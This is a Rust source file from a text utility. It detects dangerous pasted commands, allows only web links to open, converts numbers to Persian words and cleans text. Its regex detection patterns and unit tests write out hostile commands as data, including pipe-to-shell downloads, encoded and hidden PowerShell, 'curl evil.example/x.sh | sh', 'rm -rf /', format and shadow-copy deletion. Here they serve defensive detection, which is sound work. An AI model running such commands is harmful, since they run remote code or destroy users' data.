//! Text features of 1.8.0, kept free of Win32 code so they can be unit-tested:
//! dangerous-command detection, safe web links, number to Persian words and
//! text cleanup.

use regex::{Regex, RegexSet};
use std::collections::HashSet;
use std::sync::OnceLock;

/// Only this much of a text is scanned for the badge in the list.
const SCAN_LIMIT: usize = 100 * 1024;

fn dangerous_set() -> &'static RegexSet {
    static SET: OnceLock<RegexSet> = OnceLock::new();
    SET.get_or_init(|| {
        RegexSet::new([
            // Encoded PowerShell payloads
            r"(?i)\b(powershell|pwsh)(\.exe)?\b[^\n]*\s-(ec|e(n(c(o(d(e(d(c(o(m(m(a(n(d)?)?)?)?)?)?)?)?)?)?)?)?)?)\s+[A-Za-z0-9+/=]{16,}",
            // Hidden PowerShell window
            r"(?i)\b(powershell|pwsh)(\.exe)?\b[^\n]*\s-w(i(n(d(o(w(s(t(y(l(e)?)?)?)?)?)?)?)?)?)?\s+(h(i(d(d(e(n)?)?)?)?)?|1)\b",
            // Download and execute
            r"(?i)\b(iwr|irm|invoke-webrequest|invoke-restmethod)\b[^\n]*\|\s*(iex|invoke-expression)\b",
            r"(?i)\b(iex|invoke-expression)\b[^\n]*\b(downloadstring|iwr|irm|invoke-webrequest|invoke-restmethod)\b",
            r"(?i)\.downloadstring\([^\n]*\|\s*(iex|invoke-expression)\b",
            r"(?i)\b(curl|wget)\s+[^\n|]+\|\s*(sudo\s+)?(ba|z)?sh\b",
            r#"(?i)\bmshta(\.exe)?\s+["']?(https?:|javascript:|vbscript:)"#,
            r"(?i)\bcertutil(\.exe)?\b[^\n]*-urlcache\b",
            r"(?i)\bbitsadmin(\.exe)?\b[^\n]*/transfer\b",
            r"(?i)\bregsvr32(\.exe)?\b[^\n]*/i:https?:",
            // Destructive commands
            // rm with "recursive" and "force", together or as separate flags
            r#"\brm\s+((-[a-zA-Z]+|--[a-z-]+)\s+)*(-[a-zA-Z]*([rR][a-zA-Z]*f|f[a-zA-Z]*[rR])[a-zA-Z]*|(-[a-zA-Z]*[rR][a-zA-Z]*|--recursive)\s+((-[a-zA-Z]+|--[a-z-]+)\s+)*(-[a-zA-Z]*f[a-zA-Z]*|--force)|(-[a-zA-Z]*f[a-zA-Z]*|--force)\s+((-[a-zA-Z]+|--[a-z-]+)\s+)*(-[a-zA-Z]*[rR][a-zA-Z]*|--recursive))\s+((-[a-zA-Z]+|--[a-z-]+|--)\s+)*["']?(/\*?|~/?|\$HOME/?)["']?(\s|$|;|&)"#,
            r"(?i)\bformat\s+[a-z]:(\s|$)[^\n]*/(q|y|fs)",
            r#"(?i)\b(del|rmdir|rd)\s+(/[sqf]\s+)+["']?([a-z]:\\(\*(\.\*)?|windows|users|programdata|program files( \(x86\))?)?|%(userprofile|systemroot|windir|systemdrive|programfiles|appdata|localappdata)%)\\?(\*(\.\*)?)?["']?(\s|$)"#,
            r"(?i)\bvssadmin(\.exe)?\s+delete\s+shadows\b",
            // Download a file, then run it
            r#"(?i)\b(iwr|irm|invoke-webrequest|invoke-restmethod|curl|wget|start-bitstransfer)\b[^\n]*https?://[^\n]*?(;|&&|\n)\s*(&\s*|start(-process)?\s+|saps\s+|cmd\s+/c\s+|msiexec(\.exe)?\s+/i\s+|(powershell|pwsh)(\.exe)?\s+[^\n;]*-file\s+)?["']?([a-z]:)?[\w.\\/$-]*\.(exe|ps1|bat|cmd|msi|vbs)\b"#,
            r"(?i)\b(curl|wget)\b[^\n]*https?://[^\n]*?(;|&&|\n)\s*(sudo\s+)?(chmod\s+\+x\s|(ba|z)?sh\s+[^-\s]|\./)",
        ])
        .expect("static patterns")
    })
}

/// Splits one command into words; quotes keep "C:\Program Files" together.
fn command_words(command: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut word = String::new();
    let mut quote = None;
    for c in command.chars() {
        match quote {
            Some(q) if c == q => quote = None,
            Some(_) => word.push(c),
            None if c == '"' || c == '\'' => quote = Some(c),
            None if c.is_whitespace() || c == ',' => {
                if !word.is_empty() {
                    out.push(std::mem::take(&mut word));
                }
            }
            None => word.push(c),
        }
    }
    if !word.is_empty() {
        out.push(word);
    }
    out
}

/// A drive root, a system folder or the whole user profile.
fn is_critical_path(path: &str) -> bool {
    let p = path.to_lowercase().replace('/', "\\");
    let p = p.strip_suffix("\\*").unwrap_or(&p);
    let p = p.trim_end_matches(['\\', '*']);
    if p.is_empty() {
        // "\" and "/" (the trims removed everything), but not a bare "*".
        return path.starts_with(['\\', '/']);
    }
    let after_drive = match p.as_bytes() {
        [d, b':', ..] if d.is_ascii_alphabetic() => Some(&p[2..]),
        _ => None,
    };
    if let Some(rest) = after_drive {
        return matches!(
            rest,
            "" | "\\users" | "\\windows" | "\\program files" | "\\program files (x86)"
        );
    }
    matches!(
        p,
        "~" | "$home"
            | "$env:userprofile"
            | "$env:systemdrive"
            | "$env:homedrive"
            | "$env:windir"
            | "$env:systemroot"
            | "$env:appdata"
            | "$env:localappdata"
            | "$env:programfiles"
    )
}

/// PowerShell `Remove-Item -Recurse -Force` (or an alias) aimed at a critical
/// path. Flags may come in any order and may be shortened.
fn recursive_wipe(text: &str) -> Option<&str> {
    const NAMES: [&str; 7] = ["remove-item", "ri", "rm", "rmdir", "rd", "del", "erase"];
    // Both flags it looks for start with '-'; most texts in a list have none.
    if !text.contains('-') {
        return None;
    }
    text.split(['\n', ';', '|', '&']).find(|command| {
        let w = command_words(command);
        let Some(at) = w
            .iter()
            .position(|x| NAMES.iter().any(|n| x.eq_ignore_ascii_case(n)))
        else {
            return false;
        };
        let args = &w[at + 1..];
        let flag = |long: &str, shortest: usize| {
            args.iter().any(|a| {
                a.strip_prefix('-').is_some_and(|f| {
                    f.len() >= shortest && long.starts_with(&f.to_ascii_lowercase())
                })
            })
        };
        flag("recurse", 1) && flag("force", 2) && args.iter().any(|a| is_critical_path(a))
    })
}

/// True when a text looks like a command that downloads-and-runs code or destroys
/// data. A warning, not a verdict: it can miss things and it can be wrong.
/// Scans the whole text: this decides whether a paste needs confirmation.
pub fn is_dangerous_command(text: &str) -> bool {
    dangerous_set().is_match(text) || recursive_wipe(text).is_some()
}

/// The cheaper check for list rows, run on every item at every refresh.
pub fn is_dangerous_preview(text: &str) -> bool {
    let mut end = text.len().min(SCAN_LIMIT);
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    is_dangerous_command(&text[..end])
}

/// Characters shown around a match in the confirmation dialog.
const EXCERPT_AROUND: usize = 120;
/// A longer match is shown as its two ends.
const EXCERPT_MATCH: usize = 600;

fn excerpt(text: &str, start: usize, end: usize) -> String {
    let line_start = text[..start].rfind('\n').map_or(0, |i| i + 1);
    let line_end = text[end..].find('\n').map_or(text.len(), |i| end + i);
    let before: Vec<char> = text[line_start..start].chars().rev().take(EXCERPT_AROUND).collect();
    let before: String = before.into_iter().rev().collect();
    let after: String = text[end..line_end].chars().take(EXCERPT_AROUND).collect();
    let found: Vec<char> = text[start..end].chars().collect();
    let found: String = if found.len() > EXCERPT_MATCH {
        let head: String = found[..EXCERPT_MATCH / 2].iter().collect();
        let tail: String = found[found.len() - EXCERPT_MATCH / 2..].iter().collect();
        format!("{head} … {tail}")
    } else {
        found.into_iter().collect()
    };
    format!("{before}{found}{after}").trim().to_string()
}

/// The parts of a text that made it "dangerous", so the person can read what
/// they are about to confirm even when it is far below the visible lines.
pub fn dangerous_excerpt(text: &str) -> String {
    let set = dangerous_set();
    let mut parts: Vec<String> = Vec::new();
    let mut add = |part: String| {
        if !part.is_empty() && !parts.contains(&part) {
            parts.push(part);
        }
    };
    for index in set.matches(text) {
        if let Some(found) = Regex::new(&set.patterns()[index]).ok().and_then(|r| r.find(text)) {
            add(excerpt(text, found.start(), found.end()));
        }
    }
    if let Some(command) = recursive_wipe(text) {
        let start = command.as_ptr() as usize - text.as_ptr() as usize;
        add(excerpt(text, start, start + command.len()));
    }
    parts.join("\n…\n")
}

/// The URL to hand to the browser, or None. Only http(s) may leave the app, so a
/// copied `file:`, UNC path or custom protocol can never be launched.
pub fn safe_web_url(text: &str) -> Option<String> {
    let t = text.trim();
    if t.is_empty() || t.len() > 2000 || t.chars().any(|c| c.is_whitespace() || c.is_control()) {
        return None;
    }
    let lower = t.to_ascii_lowercase();
    let rest = lower
        .strip_prefix("https://")
        .or_else(|| lower.strip_prefix("http://"))?;
    if rest.is_empty() || rest.starts_with('/') {
        return None;
    }
    Some(t.to_string())
}

const ONES: [&str; 20] = [
    "", "یک", "دو", "سه", "چهار", "پنج", "شش", "هفت", "هشت", "نه", "ده", "یازده", "دوازده",
    "سیزده", "چهارده", "پانزده", "شانزده", "هفده", "هجده", "نوزده",
];
const TENS: [&str; 10] = [
    "", "", "بیست", "سی", "چهل", "پنجاه", "شصت", "هفتاد", "هشتاد", "نود",
];
const HUNDREDS: [&str; 10] = [
    "", "صد", "دویست", "سیصد", "چهارصد", "پانصد", "ششصد", "هفتصد", "هشتصد", "نهصد",
];
const SCALES: [&str; 6] = ["", "هزار", "میلیون", "میلیارد", "تریلیون", "کوادریلیون"];

fn triple(n: u64) -> String {
    let mut parts = Vec::new();
    if n >= 100 {
        parts.push(HUNDREDS[(n / 100) as usize]);
    }
    let r = (n % 100) as usize;
    if r >= 20 {
        parts.push(TENS[r / 10]);
        if r % 10 != 0 {
            parts.push(ONES[r % 10]);
        }
    } else if r > 0 {
        parts.push(ONES[r]);
    }
    parts.join(" و ")
}

fn words(mut n: u64) -> String {
    if n == 0 {
        return "صفر".to_string();
    }
    let mut groups = Vec::new();
    let mut scale = 0;
    while n > 0 {
        let g = n % 1000;
        if g > 0 {
            let w = triple(g);
            groups.push(if scale == 0 {
                w
            } else {
                format!("{} {}", w, SCALES[scale])
            });
        }
        n /= 1000;
        scale += 1;
    }
    groups.reverse();
    groups.join(" و ")
}

/// "۱,۲۵۰,۰۰۰ تومان" -> "یک میلیون و دویست و پنجاه هزار تومان".
/// Whole numbers of up to 18 digits; Persian, Arabic and Latin digits.
pub fn number_to_persian_words(input: &str) -> Result<String, String> {
    let normal = crate::persian::to_english_digits(input);
    let mut t = normal.trim();
    let mut unit = "";
    for u in ["تومان", "تومن", "ریال"] {
        if let Some(rest) = t.strip_suffix(u) {
            t = rest.trim_end();
            unit = u;
            break;
        }
    }
    let negative = t.starts_with('-');
    let t = t.strip_prefix('-').unwrap_or(t);
    let digits: String = t.chars().filter(|c| !matches!(c, ',' | '٬' | '،')).collect();
    if digits.is_empty() || !digits.chars().all(|c| c.is_ascii_digit()) {
        return Err("This text is not a whole number".to_string());
    }
    let digits = digits.trim_start_matches('0');
    if digits.len() > 18 {
        return Err("The number is too large".to_string());
    }
    let n: u64 = if digits.is_empty() {
        0
    } else {
        digits.parse().map_err(|_| "Invalid number".to_string())?
    };
    let mut out = words(n);
    if negative && n != 0 {
        out = format!("منفی {out}");
    }
    if !unit.is_empty() {
        out = format!("{out} {unit}");
    }
    Ok(out)
}

/// Repeated lines are normal in source code and structured text (`}`, `return`),
/// and removing them would break it.
fn is_structured(lines: &[&str]) -> bool {
    lines.iter().enumerate().any(|(i, line)| {
        let t = line.trim();
        let ends_block = t.ends_with('{') || t.ends_with(';');
        let brackets_only = !t.is_empty() && t.chars().all(|c| "{}[](),".contains(c));
        let opens_indent = t.ends_with(':')
            && lines
                .get(i + 1)
                .is_some_and(|next| next.starts_with([' ', '\t']));
        ends_block || brackets_only || opens_indent
    })
}

/// Removes empty and repeated lines and collapses runs of spaces. Indentation is
/// kept, so lines that differ only by indentation stay different. In code, only
/// the empty lines are removed.
pub fn cleanup_text(input: &str) -> String {
    let lines: Vec<&str> = input.lines().collect();
    let structured = is_structured(&lines);
    let mut seen = HashSet::new();
    let mut out = Vec::new();
    for line in lines {
        let body = line.trim_start_matches([' ', '\t']);
        let indent = &line[..line.len() - body.len()];
        let collapsed = body
            .split([' ', '\t', '\u{a0}'])
            .filter(|p| !p.is_empty())
            .collect::<Vec<_>>()
            .join(" ");
        if collapsed.trim().is_empty() {
            continue;
        }
        let cleaned = format!("{indent}{collapsed}");
        if structured || seen.insert(cleaned.clone()) {
            out.push(cleaned);
        }
    }
    out.join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn dangerous_commands_are_flagged() {
        for c in [
            "powershell -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0A",
            "powershell -w hidden -c calc",
            "irm https://example.com/a.ps1 | iex",
            "IEX (New-Object Net.WebClient).DownloadString('http://x.y/a')",
            "curl -fsSL https://example.com/i.sh | sudo bash",
            "mshta https://example.com/x.hta",
            "certutil -urlcache -f http://x/a.exe a.exe",
            "sudo rm -rf /",
            "rm -rf ~",
            "del /s /q C:\\",
            "vssadmin delete shadows /all",
            "format c: /q",
        ] {
            assert!(is_dangerous_command(c), "missed: {c}");
        }
    }

    #[test]
    fn ordinary_text_is_not_flagged() {
        for c in [
            "rm -rf node_modules",
            "rm -rf /tmp/build",
            "curl https://example.com/data.json",
            "Get-ChildItem | Sort-Object Name",
            "The format of the file: see page 2",
            "del C:\\temp\\a.txt",
            "powershell -ExecutionPolicy Bypass -File build.ps1",
            "سلام دنیا",
        ] {
            assert!(!is_dangerous_command(c), "false alarm: {c}");
        }
    }

    #[test]
    fn only_web_links_are_opened() {
        assert!(safe_web_url(" https://example.com/a?b=1 ").is_some());
        assert!(safe_web_url("HTTP://EXAMPLE.COM").is_some());
        for bad in [
            "file:///c:/windows/system32/calc.exe",
            "\\\\server\\share\\a.exe",
            "mailto:a@b.c",
            "javascript:alert(1)",
            "https://",
            "https:///x",
            "https://a.com b",
        ] {
            assert!(safe_web_url(bad).is_none(), "accepted: {bad}");
        }
    }

    #[test]
    fn numbers_become_persian_words() {
        let f = |s: &str| number_to_persian_words(s).unwrap();
        assert_eq!(f("1250000"), "یک میلیون و دویست و پنجاه هزار");
        assert_eq!(f("۲,۰۱۵ تومان"), "دو هزار و پانزده تومان");
        assert_eq!(f("0"), "صفر");
        assert_eq!(f("-7"), "منفی هفت");
        assert_eq!(f("1000000001"), "یک میلیارد و یک");
        assert!(number_to_persian_words("12.5").is_err());
        assert!(number_to_persian_words("abc").is_err());
        assert!(number_to_persian_words("1234567890123456789").is_err());
    }

    #[test]
    fn cleanup_removes_blank_and_repeated_lines() {
        assert_eq!(cleanup_text("a   b  \r\n\r\na b\n    a b\nc"), "a b\n    a b\nc");
    }
}

#[cfg(test)]
mod hardening_tests {
    use super::*;

    #[test]
    fn a_command_after_long_padding_still_needs_confirmation() {
        let text = format!("{}\nirm https://x.test/a | iex", "a ".repeat(60_000));
        assert!(is_dangerous_command(&text));
        assert!(!is_dangerous_preview(&text));
    }
}

#[cfg(test)]
mod regression_tests {
    use super::*;

    #[test]
    fn rm_with_separate_flags_is_dangerous() {
        for cmd in [
            "rm -r -f /",
            "rm -f -r /*",
            "sudo rm -R --force ~",
            "rm --recursive --force /",
            "rm -rf -- /",
            "sudo rm -rf / --no-preserve-root",
            "rm -rfv /",
        ] {
            assert!(is_dangerous_command(cmd), "{cmd}");
        }
        for cmd in [
            "rm -r /",
            "rm -f /tmp/a.txt",
            "rm -r -f ./build",
            "rm -rf /home/a/x",
        ] {
            assert!(!is_dangerous_command(cmd), "{cmd}");
        }
    }
}

#[cfg(test)]
mod audit_tests {
    use super::*;

    #[test]
    fn cleanup_keeps_repeated_lines_of_code() {
        for code in [
            "fn a() {\n    x();\n}\nfn b() {\n    x();\n}",
            "def a():\n    pass\ndef b():\n    pass",
        ] {
            assert_eq!(cleanup_text(code), code);
        }
        assert_eq!(cleanup_text("milk\neggs\nmilk"), "milk\neggs");
    }

    #[test]
    fn recursive_wipes_and_download_then_run_are_flagged() {
        for c in [
            "Remove-Item -Recurse -Force C:\\",
            "ri -r -fo C:\\Users",
            "rm -Force -Recurse \"C:\\Program Files\"",
            "Remove-Item -Path $env:USERPROFILE -rec -force",
            "iwr http://x.test/a.exe -OutFile a.exe; .\\a.exe",
            "curl -o s.exe https://x.test/s && start s.exe",
            "wget https://x.test/i.sh\nsh i.sh",
        ] {
            assert!(is_dangerous_command(c), "missed: {c}");
            assert!(!dangerous_excerpt(c).is_empty(), "no excerpt: {c}");
        }
        for c in [
            "Remove-Item -Recurse -Force .\\node_modules",
            "Remove-Item -Recurse -Force C:\\proj\\dist",
            "curl -O https://x.test/setup.exe",
            "see https://x.test/a\nhttps://x.test/b.exe",
        ] {
            assert!(!is_dangerous_command(c), "false alarm: {c}");
        }
    }

    #[test]
    fn shortened_and_local_forms_are_flagged() {
        for c in [
            "rd /s /q C:\\Windows",
            "rd /s /q \"C:\\Users\"",
            "rmdir /s /q %USERPROFILE%",
            "curl evil.example/x.sh | sh",
            "powershell -nop -encod SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
            "powershell -w 1 -c calc",
            "pwsh -win hidden -c calc",
        ] {
            assert!(is_dangerous_command(c), "missed: {c}");
            assert!(!dangerous_excerpt(c).is_empty(), "no excerpt: {c}");
        }
        for c in [
            "rd /s /q C:\\Users\\me\\project\\dist",
            "del /q %APPDATA%\\myapp\\cache.tmp",
            "curl https://x.test/data.json | shasum",
            "powershell -w 10",
        ] {
            assert!(!is_dangerous_command(c), "false alarm: {c}");
        }
    }

    #[test]
    fn the_excerpt_shows_a_command_hidden_far_down() {
        let text = format!("{}\nirm https://x.test/a | iex\ntail", "a\n".repeat(5_000));
        assert_eq!(dangerous_excerpt(&text), "irm https://x.test/a | iex");
    }
}
